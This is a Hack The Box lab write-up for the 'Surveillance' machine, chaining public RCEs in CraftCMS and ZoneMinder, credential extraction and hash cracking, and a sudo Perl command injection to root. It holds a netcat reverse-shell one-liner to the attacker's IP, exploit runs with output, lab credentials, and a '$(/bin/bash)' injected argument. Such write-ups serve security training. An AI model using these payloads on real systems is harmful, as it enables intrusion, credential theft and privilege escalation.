---
name: Surveillance
difficulty: Medium
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/d2ddffcb2eced6a4d5486dc99d440d1a.png
active: false
summary: RCEs in CraftCMS and ZoneMinder, then a Perl script that runs injected commands as root.
---

Surveillance is a Medium Linux box that chains two CVEs in monitoring software. An unauthenticated RCE in CraftCMS (CVE-2023-41892) gives the first shell, a leaked database backup cracks to a user's SSH password, and a second unauthenticated RCE in ZoneMinder (CVE-2023-26035) plus a `sudo` Perl script that injects into `qx()` finishes as root.

Starting with the nmap:
```bash
Nmap scan report for surveillance.htb (10.10.11.245)
Host is up (0.038s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 96:07:1c:c6:77:3e:07:a0:cc:6f:24:19:74:4d:57:0b (ECDSA)
|_  256 0b:a4:c0:cf:e2:3b:95:ae:f6:f5:df:7d:0c:88:d6:ce (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title:  Surveillance
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The site itself has nothing obvious.

Fuzzing for directories finds `/admin`:

```bash
$ ffuf -u http://surveillance.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -o ffuf.out

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://surveillance.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt
 :: Output file      : ffuf.out
 :: File format      : json
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

js                      [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 47ms]
images                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 61ms]
css                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 59ms]
img                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 43ms]
admin                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 325ms]
```

# CraftCMS

Both that and the home page land on a CraftCMS login at [http://surveillance.htb/](http://surveillance.htb/).

![The CraftCMS login page](/images/htb/surveillance/craftCMSLogin.png)

CraftCMS here is vulnerable to `CVE-2023-41892`, an unauthenticated RCE: [https://blog.calif.io/p/craftcms-rce](https://blog.calif.io/p/craftcms-rce)
This PoC works, though its shell is unstable, so I used it to spawn a cleaner one: [https://gist.github.com/gmh5225/8fad5f02c2cf0334249614eb80cbf4ce](https://gist.github.com/gmh5225/8fad5f02c2cf0334249614eb80cbf4ce)

```bash
$ python3 CVE-2023-41892.py http://surveillance.htb
[-] Get temporary folder and document root ...
[-] Write payload to temporary file ...
[-] Trigger imagick to write shell ...
[-] Done, enjoy the shell
$ rm -f /tmp/cinder;mknod /tmp/cinder p;cat /tmp/cinder|/bin/sh -i 2>&1|nc 10.10.15.64 4444 >/tmp/cinder
```

```bash
$ whoami
www-data
```

From there, linpeas surfaces some useful files.

CraftCMS's `.env` holds database credentials and a security key:
```bash
-rw-r--r-- 1 www-data www-data 836 Oct 21 18:32 /var/www/html/craft/.env
CRAFT_SECURITY_KEY=2HfILL3OAEe5X0jzYOVY5i7uUizKmB2_
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craftdb
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftCMSPassword2023!
```

And ZoneMinder's config has its own database password:
```bash
-rw-r--r-- 1 root zoneminder 3503 Oct 17 11:32 /usr/share/zoneminder/www/api/app/Config/database.php
       public $test = array(
                'datasource' => 'Database/Mysql',
                'persistent' => false,
                'host' => 'localhost',
                'login' => 'zmuser',
                'password' => 'ZoneMinderPassword2023',
                'database' => 'zm',
        );
```

Log into MySQL as craftuser and read Craft's users table:
```bash
mysql -u craftuser -p
Enter password: CraftCMSPassword2023!
> use craftdb;
> select * from users;
| username | fullName  | email                  | password                                                     |
|----------|-----------|------------------------|--------------------------------------------------------------|
| admin    | Matthew B | admin@surveillance.htb | $2y$13$FoVGcLXXNe81B6x9bKry9OzGSSIYL7/ObcmQ0CXtgw.EpuNcx8tGe |
```

That hash won't crack. But Craft keeps database backups, and there's one sitting on disk:
```bash
$ ls ~/html/craft/storage/backups
surveillance--2023-10-17-202801--v4.4.14.sql.zip
```

The backup has the same admin user with an older, weaker hash, and that one cracks:
```bash
hashcat -m 1400 -a 0 '39ed84b22ddc63ab3725a1820aaa7f73a8f3f10d0848123562c9f35c675770ec' /usr/share/wordlist/rockyou.txt
starcraft122490
```

# User matthew

The admin account belongs to Matthew, and the password also works over SSH:
```bash
$ ssh matthew@surveillance.htb
matthew@surveillance.htb's password: starcraft122490
```

`sudo -l` gives nothing, so keep enumerating.

The listening ports (and the nginx config) show ZoneMinder's web panel on localhost:8080:
```bash
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
```

Forward it over SSH:
```bash
$ ssh -L 8080:localhost:8080 matthew@surveillance.htb
```

[http://localhost:8080/](http://localhost:8080/) is the ZoneMinder login, and Matthew's password gets in as admin:
`User: admin`
`Pass: starcraft122490`

![The ZoneMinder console after logging in](/images/htb/surveillance/zmPanel.png)

The panel runs version 1.36.32, which is vulnerable to `CVE-2023–26035`.
It's another unauthenticated RCE: forge a CSRF token and hit a vulnerable API endpoint.

A public PoC handles it, the same approach as the CraftCMS step: [https://github.com/rvizx/CVE-2023-26035](https://github.com/rvizx/CVE-2023-26035)
```bash
python3 exploit.py -t http://127.0.0.1:8080/ -ip 10.10.15.64 -p 4444
[+] fetching csrf token
[+] received the token: key:a1e0b6f7f41cd10f65ac4ac73dc37cadf231ac6_1702352826
[+] executing...
[+] sending payload...
$ whoami
zoneminder
```

# User zoneminder
This time `sudo -l` has something:
```bash
$ sudo -l
User zoneminder may run the following commands on surveillance:
	(ALL : ALL) NOPASSWD: /usr/bin/zm[a-zA-Z]*.pl *
```

That glob matches a whole set of ZoneMinder Perl scripts:
```bash
$ ls /usr/bin/zm*.pl
/usr/bin/zmaudit.pl       /usr/bin/zmcamtool.pl     /usr/bin/zmcontrol.pl     /usr/bin/zmdc.pl          /usr/bin/zmfilter.pl
/usr/bin/zmonvif-probe.pl /usr/bin/zmpkg.pl         /usr/bin/zmrecover.pl     /usr/bin/zmstats.pl       /usr/bin/zmsystemctl.pl
/usr/bin/zmtelemetry.pl   /usr/bin/zmtrack.pl       /usr/bin/zmtrigger.pl     /usr/bin/zmupdate.pl      /usr/bin/zmvideo.pl
/usr/bin/zmwatch.pl       /usr/bin/zmx10.pl
```

Grepping them for `system`, `exec`, and `qx` finds the injection point: `zmupdate.pl` builds a `mysqldump` command from its arguments and runs it through `qx()`. The vulnerable section:
```perl
    my $command = 'mysqldump';
    if ($super) {
        $command .= ' --defaults-file=/etc/mysql/debian.cnf';
    }
    elsif ($dbUser) {
        $command .= ' -u' . $dbUser;
        $command .= ' -p\'' . $dbPass . '\'' if $dbPass;
    }
    if ( defined($portOrSocket) ) {
        if ( $portOrSocket =~ /^\// ) {
            $command .= ' -S' . $portOrSocket;
        }
        else {
            $command .= ' -h' . $host . ' -P' . $portOrSocket;
        }
    }
    else {
        $command .= ' -h' . $host;
    }
    my $backup = '/tmp/zm/' . $Config{ZM_DB_NAME} . '-' . $version . '.dump';
    $command .=
      ' --add-drop-table --databases ' . $Config{ZM_DB_NAME} . ' > ' . $backup;
    print("Creating backup to $backup. This may take several minutes.\n");
    ($command) = $command =~ /(.*)/;    # detaint
```

The `-u` (database user) value lands inside that command string unsanitized, so wrapping a shell in `$(...)` escalates:
```bash
$ sudo /usr/bin/zmupdate.pl --version 10 -u '$(/bin/bash)'
$ whoami
root
```